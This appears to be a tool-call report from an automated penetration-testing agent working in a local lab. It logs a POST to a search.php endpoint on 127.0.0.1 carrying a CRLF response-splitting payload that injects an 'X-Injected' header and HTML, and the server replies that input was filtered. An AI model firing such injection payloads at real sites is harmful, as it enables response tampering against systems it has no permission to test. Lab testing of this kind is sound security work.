# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: lfi_http_response_split_search
- **Call ID**: 3JWsZgXJBGpdkiN0aComGIVdWzT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: username=test%0d%0aX-Injected%3a%20true%0d%0a%0d%0a<html>injected</html>
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (321 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 72

username=test%0d%0aX-Injected%3a%20true%0d%0a%0d%0a<html>injected</html>
[info] remote 127.0.0.1:8080 is open
[info] dns: 108ns, connect: 341.331µs, server: 3.081388ms, total: 3.690055ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:321] saved to /home/djx/yakit-projects/temp/http-request-3061738246.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-4084187643.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:23:35 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
